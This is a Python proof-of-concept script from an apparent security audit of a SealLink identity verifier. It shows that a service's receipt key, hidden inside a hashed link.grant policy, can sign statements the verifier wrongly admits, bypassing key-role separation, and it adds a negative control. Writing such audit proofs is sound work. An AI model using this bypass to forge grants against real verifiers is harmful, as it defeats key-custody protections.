#!/usr/bin/env python3
"""
PoC for S1-NEW2 [Class I — MEDIUM, Brand-New Phase 2 Code-Level Finding]:
SL-IDEN-003 Key-Role Separation Bypass — resolve_role_policy Never Cross-Checks
Revealed link.<role> = {"p": H} Keys Against manifest.service.receipt_key,
Allowing service.receipt_key to Directly Sign link.grant Statements/Grants.

Citations:
  - spec/SPEC-03-identity-and-custody.md §1.2 (SL-IDEN-003, L43)
  - tools/seallink_verifier.py resolve_role_policy (L4676-4700), resolve_manifest (L5627-5647), verify_statement (L18814)
"""

from __future__ import annotations

import seallink_ref as sl
import seallink_verifier as sv

NOW = 1_770_000_000
TIP = 750_000


def _bh(h: int) -> str:
    return sl.sha256(f"new2-blk-{h}".encode("utf-8")).hex()


def _make_chain(v: sv.Tier1Verifier, name: str, reg: dict, owner_pol: dict, val_obj: dict, man: dict) -> sv.ChainView:
    blks = {_bh(h): h for h in range(TIP - 3000, TIP + 1)}
    btimes = {str(h): (NOW - 300) - (TIP - h) * 600 for h in range(TIP - 3000, TIP + 1)}
    nrec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=748000, update_height=749000)
    for u in nrec["updates"]:
        uh = u["confirmed_height"]
        u["block_hash"] = _bh(uh)
        u["block_time"] = btimes[str(uh)]
    man_sha = sl.content_addr(man)
    return sv.ChainView(
        {
            "network": v.pinned_network,
            "genesis": v.pinned_genesis,
            "tip_height": TIP,
            "tip_hash": _bh(TIP),
            "tip_header_time": NOW - 60,
            "tip_first_sight": NOW - 30,
            "now": NOW,
            "clock_watermark": NOW - 100,
            "tip_median_time_past": NOW - 300,
            "credible_utc_interval": [NOW - 10, NOW + 10],
            "best_header_height": TIP,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "observation_bracket": {
                "consistent": True,
                "start": {"height": TIP, "hash": _bh(TIP)},
                "end": {"height": TIP, "hash": _bh(TIP)},
            },
            "comparison_peers": [
                {"id": "p1", "height": TIP, "hash_at_tip": _bh(TIP), "healthy": True},
                {"id": "p2", "height": TIP, "hash_at_tip": _bh(TIP), "healthy": True},
            ],
            "blocks": blks,
            "block_times": btimes,
            "names": {name: nrec},
            "txs": {},
            "utxos": {},
            "manifests": {man_sha: man},
        }
    )


def main() -> None:
    assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"
    v = sv.Tier1Verifier(require_jsonschema=True)
    net, genesis = v.pinned_network, v.pinned_genesis

    own_sk = sl.deterministic_privkey("poc-new2-owner")
    own_pol = {"kind": "key", "pk": sl.compressed_pubkey(own_sk)}
    rcpt_sk = sl.deterministic_privkey("poc-new2-receipt-key")
    rcpt_pk = sl.xonly_pubkey(rcpt_sk)
    fresh_sk = sl.deterministic_privkey("poc-new2-fresh")
    fresh_pk = sl.xonly_pubkey(fresh_sk)

    # --- Positive Exploit: service.receipt_key embedded in link.grant={"p": H([K_receipt, K_fresh])} ---
    grant_pol = {"m": 1, "pks": sorted([rcpt_pk, fresh_pk])}
    grant_pin_h = sl.sha256(sl.jcs_encode(grant_pol)).hex()
    man = {
        "type": "seallink-manifest/1",
        "network": net,
        "owner": "id/svc",
        "seq": 1,
        "service": {
            "service_type": "mail",
            "actions": ["mail/list"],
            "receipt_key": rcpt_pk,
            "endpoint": "https://mail.example.com",
        },
    }
    man_sha = sl.content_addr(man)
    reg = {"txid": sl.sha256(b"poc-new2-reg").hex(), "vout": 0}
    chain = _make_chain(v, "id/svc", reg, own_pol, {"link": {"grant": {"p": grant_pin_h}}, "m": {"h": man_sha, "s": 1}}, man)

    # 1) resolve_name and resolve_manifest both ADMIT even though link.grant includes service.receipt_key
    nrec, nerr = v.resolve_name("id/svc", chain)
    assert nerr is None and nrec is not None
    man_res, merr = v.resolve_manifest("id/svc", nrec, {man_sha: man}, chain, None, record_head=False)
    assert merr is None and man_res is not None

    # 2) verify_statement signed DIRECTLY by service.receipt_key (rcpt_sk) under link.grant -> ADMIT (even with owner_manifest passed!)
    iss_pin = {"name": "id/svc", "registration": reg, "owner_policy": own_pol}
    st_p = {
        "type": "seallink-statement/1",
        "network": net,
        "genesis": genesis,
        "issuer": iss_pin,
        "statement_kind": "config-section",
        "subject": {"host_id": "h1", "section": "policy"},
        "seq": 1,
        "not_before": NOW - 3600,
        "not_after": NOW + 3600,
        "body_sha256": sl.sha256(b"svc-config").hex(),
    }
    st_env = {
        "payload": st_p,
        "signatures": {
            "policy": grant_pol,
            "sigs": [{"pk": rcpt_pk, "sig": sl.schnorr_sign(sl.signing_digest(st_p), rcpt_sk)}],
        },
    }
    j = sv.FencedJournal("41" * 32, chain_scope=(net, genesis))
    r_stmt = v.verify_statement(st_env, chain, owner_manifest=man, journal=j, trust_root_pin=iss_pin, local_host_id="h1")
    assert r_stmt.verdict == "ADMIT", f"Expected ADMIT reusing service.receipt_key as link.grant, got {r_stmt}"
    print("PASS [positive]: resolve_name, resolve_manifest, AND verify_statement(owner_manifest=man) all ADMIT a statement signed directly by manifest.service.receipt_key under dormant link.grant={p: H([K_receipt, K_fresh])}")

    # --- Negative Control: Direct link.grant == service.receipt_key (without {"p": H}) is refused NAME_VALUE_INVALID in resolve_manifest ---
    man_c = {**man, "owner": "id/svcc"}
    man_c_sha = sl.content_addr(man_c)
    reg_c = {"txid": sl.sha256(b"poc-new2-reg-ctrl").hex(), "vout": 0}
    chain_c = _make_chain(v, "id/svcc", reg_c, own_pol, {"link": {"grant": rcpt_pk}, "m": {"h": man_c_sha, "s": 1}}, man_c)
    nrec_c, nerr_c = v.resolve_name("id/svcc", chain_c)
    assert nerr_c is None and nrec_c is not None
    _, merr_c = v.resolve_manifest("id/svcc", nrec_c, {man_c_sha: man_c}, chain_c, None, record_head=False)
    assert merr_c == "NAME_VALUE_INVALID", f"Control direct link.grant == receipt_key expected NAME_VALUE_INVALID, got {merr_c}"
    print("PASS [negative-control]: Direct link.grant == manifest.service.receipt_key is refused NAME_VALUE_INVALID in resolve_manifest")


if __name__ == "__main__":
    main()
